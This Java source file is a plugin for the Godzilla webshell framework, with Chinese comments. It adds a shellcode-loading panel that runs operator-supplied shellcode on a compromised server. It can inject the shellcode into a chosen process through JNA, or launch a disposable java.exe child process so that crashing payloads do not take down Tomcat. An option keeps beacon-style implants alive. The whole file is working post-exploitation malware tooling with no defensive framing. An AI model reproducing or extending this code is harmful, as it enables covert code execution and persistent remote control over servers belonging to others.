package shells.plugins.java;

import core.annotation.PluginAnnotation;
import core.shell.ShellEntity;
import core.ui.ShellManage;
import core.ui.component.dialog.GOptionPane;
import java.awt.BorderLayout;
import java.awt.Component;
import java.awt.FlowLayout;
import java.awt.event.ActionEvent;
import java.awt.event.ActionListener;
import java.io.InputStream;
import java.lang.reflect.Method;
import javax.swing.JCheckBox;
import javax.swing.JComboBox;
import javax.swing.JLabel;
import javax.swing.JPanel;
import util.Log;
import util.functions;

/**
 * Java 内存加载插件（原 shells.plugins.java.ShellcodeLoader）。
 *
 * 在 ShellcodeLoader 面板顶部增加一个“加载方式”下拉框：
 *   - 注入进程 (JNA)      原有行为：把 shellcode 注入 excuteFile 指定的进程（依赖 GodzillaJna.jar）
 *   - JVM 子进程 (隔离)    把 assets/childrunner.jar 交给 payload.jvmShellcodeChild()，在目标机另起一次性
 *                          java.exe 执行 shellcode；peToShellcode/CS 类会 ExitProcess 的载荷只杀子进程，不带走 Tomcat
 *
 * 注：原“JVM 进程内 (无子进程)”模式已移除——peToShellcode 产物和不少第三方 shellcode 会直接 ExitProcess，
 * 在目标 Java 进程里跑会把整个 web 带走，风险不可接受。
 *
 * JNA 分支仍复用父类 ShellcodeLoader 的 loadButtonClick/runButtonClick（反射调用），行为与原来完全一致。
 */
@PluginAnnotation(payloadName = "JavaDynamicPayload", Name = "ShellcodeLoader", DisplayName = "内存加载")
public class ShellcodeLoader extends shells.plugins.generic.ShellcodeLoader {
    private static final String CLASS_NAME = "plugin.ShellcodeLoader";

    private static final String MODE_JNA = "注入进程 (JNA)";
    private static final String MODE_CHILD = "JVM 子进程 (隔离)";

    private JarLoader jarLoader;
    private boolean loadJar = false;
    private JComboBox modeComboBox;
    private JCheckBox keepChildBox;
    private byte[] childRunnerJar;

    private boolean loadJar(byte[] jar) {
        if (this.loadJar) {
            return this.loadJar;
        }
        if (this.jarLoader == null) {
            try {
                if (this.jarLoader == null) {
                    ShellManage shellManage = this.shellEntity.getFrame();
                    this.jarLoader = (JarLoader) shellManage.getPlugin("JarLoader");
                }
            } catch (Exception e) {
                GOptionPane.showMessageDialog((Component) this.shellEntity.getFrame(), (Object) "no find plugin JarLoader!");
                return false;
            }
        }
        if (!(this.loadJar = this.jarLoader.hasClass("jna.sun.jna.platform.godzilla.AsmCodeLoad"))) {
            this.loadJar = this.jarLoader.loadJar(jar);
        }
        return this.loadJar;
    }

    @Override
    public boolean load() {
        if (!this.loadState) {
            try {
                InputStream inputStream = this.getClass().getResourceAsStream("assets/ShellcodeLoader.classs");
                byte[] data = functions.readInputStream(inputStream);
                inputStream.close();
                inputStream = this.getClass().getResourceAsStream("assets/GodzillaJna.jar");
                byte[] jar = functions.readInputStream(inputStream);
                inputStream.close();
                if (this.loadJar(jar)) {
                    Log.log(String.format("LoadJar : %s", true));
                    this.loadState = this.payload.include(CLASS_NAME, data);
                }
            } catch (Exception e) {
                Log.error(e);
                GOptionPane.showMessageDialog((Component) this.corePanel, (Object) e.getMessage(), (String) "提示", (int) 2);
            }
        }
        return this.loadState;
    }

    @Override
    public String getClassName() {
        return CLASS_NAME;
    }

    @Override
    public void init(ShellEntity shellEntity) {
        super.init(shellEntity);

        this.modeComboBox = new JComboBox(new Object[]{MODE_JNA, MODE_CHILD});
        this.keepChildBox = new JCheckBox("保持运行");
        this.keepChildBox.setToolTipText("子进程执行完 payload 后保持存活（beacon 类 shellcode）");

        // 重新排布 ShellcodeLoader 页：顶栏（注入进程/加载方式/Load/Run）+ 下方 shellcode 输入区
        this.shellcodeLoaderPanel.removeAll();
        this.shellcodeLoaderPanel.setLayout(new BorderLayout());
        JPanel bar = new JPanel(new FlowLayout(FlowLayout.LEFT, 4, 2));
        bar.add(this.excuteFileLabel);
        bar.add(this.excuteFileTextField);
        bar.add(this.archLabel);
        bar.add(new JLabel("加载方式:"));
        bar.add(this.modeComboBox);
        bar.add(this.keepChildBox);
        bar.add(this.loadButton);
        bar.add(this.runButton);
        this.shellcodeLoaderPanel.add(bar, BorderLayout.NORTH);
        this.shellcodeLoaderPanel.add(this.shellcodeTextScrollPane, BorderLayout.CENTER);

        // 父类 init 已把 Load/Run 绑到私有 loadButtonClick/runButtonClick，这里改成我们自己的分发
        ActionListener[] loadListeners = this.loadButton.getActionListeners();
        for (int i = 0; i < loadListeners.length; i++) {
            this.loadButton.removeActionListener(loadListeners[i]);
        }
        ActionListener[] runListeners = this.runButton.getActionListeners();
        for (int i = 0; i < runListeners.length; i++) {
            this.runButton.removeActionListener(runListeners[i]);
        }
        this.loadButton.addActionListener(new ActionListener() {
            public void actionPerformed(ActionEvent e) {
                onLoad();
            }
        });
        this.runButton.addActionListener(new ActionListener() {
            public void actionPerformed(ActionEvent e) {
                onRun();
            }
        });
        this.modeComboBox.addActionListener(new ActionListener() {
            public void actionPerformed(ActionEvent e) {
                updateMode();
            }
        });
        updateMode();
    }

    private boolean isChildMode() {
        return this.modeComboBox != null && MODE_CHILD.equals(this.modeComboBox.getSelectedItem());
    }

    private void updateMode() {
        boolean child = isChildMode();
        this.excuteFileLabel.setEnabled(!child);
        this.excuteFileTextField.setEnabled(!child);
        this.archLabel.setEnabled(!child);
        this.loadButton.setEnabled(!child);
        this.runButton.setEnabled(true);
        if (this.keepChildBox != null) {
            this.keepChildBox.setEnabled(child);
            if (!child) {
                this.keepChildBox.setSelected(false);
            }
        }
    }

    private void onLoad() {
        if (isChildMode()) {
            GOptionPane.showMessageDialog((Component) this.corePanel,
                    (Object) "该模式无需 Load，直接点 Run 执行 shellcode", (String) "提示", (int) 1);
            return;
        }
        invokeSuper("loadButtonClick");
    }

    private void onRun() {
        if (!isChildMode()) {
            invokeSuper("runButtonClick");
            return;
        }
        String shellcodeHex = this.shellcodeTextArea.getText().trim();
        if (shellcodeHex.length() == 0) {
            GOptionPane.showMessageDialog((Component) this.corePanel, (Object) "shellcodeHex 为空", (String) "提示", (int) 2);
            return;
        }
        try {
            runChild(shellcodeHex);
        } catch (NoSuchMethodException e) {
            GOptionPane.showMessageDialog((Component) this.corePanel,
                    (Object) "当前 payload 不支持此加载方式（需 JavaAShell）", (String) "提示", (int) 2);
        } catch (Throwable e) {
            Log.error(e);
            GOptionPane.showMessageDialog((Component) this.corePanel, (Object) String.valueOf(e), (String) "提示", (int) 2);
        }
    }

    /** 隔离模式：把 assets/childrunner.jar 交给 payload，目标端起一个一次性 java.exe 子进程执行 shellcode。 */
    private void runChild(String shellcodeHex) throws Exception {
        if (this.childRunnerJar == null) {
            InputStream in = this.getClass().getResourceAsStream("assets/childrunner.jar");
            if (in == null) {
                throw new IllegalStateException("缺少插件资源 assets/childrunner.jar");
            }
            try {
                this.childRunnerJar = functions.readInputStream(in);
            } finally {
                try {
                    in.close();
                } catch (Exception ignore) {
                }
            }
        }
        Method m = this.payload.getClass().getMethod("jvmShellcodeChild", String.class, byte[].class, boolean.class, boolean.class);
        Object r = m.invoke(this.payload, shellcodeHex, this.childRunnerJar, Boolean.FALSE, Boolean.valueOf(this.keepChildBox.isSelected()));
        String s = r == null ? "(无输出)" : r.toString();
        Log.log(s);
        GOptionPane.showMessageDialog((Component) this.corePanel, (Object) s, (String) "提示", (int) 1);
    }

    /** 复用父类的私有 loadButtonClick / runButtonClick（JNA 分支行为不变） */
    private void invokeSuper(String methodName) {
        try {
            Method m = shells.plugins.generic.ShellcodeLoader.class.getDeclaredMethod(methodName, ActionEvent.class);
            m.setAccessible(true);
            m.invoke(this, new ActionEvent(this.corePanel, ActionEvent.ACTION_PERFORMED, methodName));
        } catch (Throwable e) {
            Log.error(e);
            GOptionPane.showMessageDialog((Component) this.corePanel, (Object) String.valueOf(e), (String) "提示", (int) 2);
        }
    }
}
